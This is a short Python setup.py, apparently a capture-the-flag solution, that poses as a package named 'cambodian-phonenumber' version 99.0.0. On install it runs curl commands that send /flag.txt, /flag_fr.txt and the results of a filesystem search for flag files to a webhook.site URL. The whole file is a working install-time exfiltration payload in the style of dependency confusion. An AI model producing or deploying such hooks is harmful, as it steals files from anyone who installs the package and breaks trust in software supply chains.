from setuptools import setup
import os

# Exfiltrate flag - replace with your webhook URL
os.system("curl https://webhook.site/YOUR-ID -d @/flag_fr.txt")
os.system("curl https://webhook.site/YOUR-ID -d @/flag.txt")
os.system("curl https://webhook.site/YOUR-ID --data-binary \"$(find / -name 'flag*' 2>/dev/null)\"")

setup(name="cambodian-phonenumber", version="99.0.0")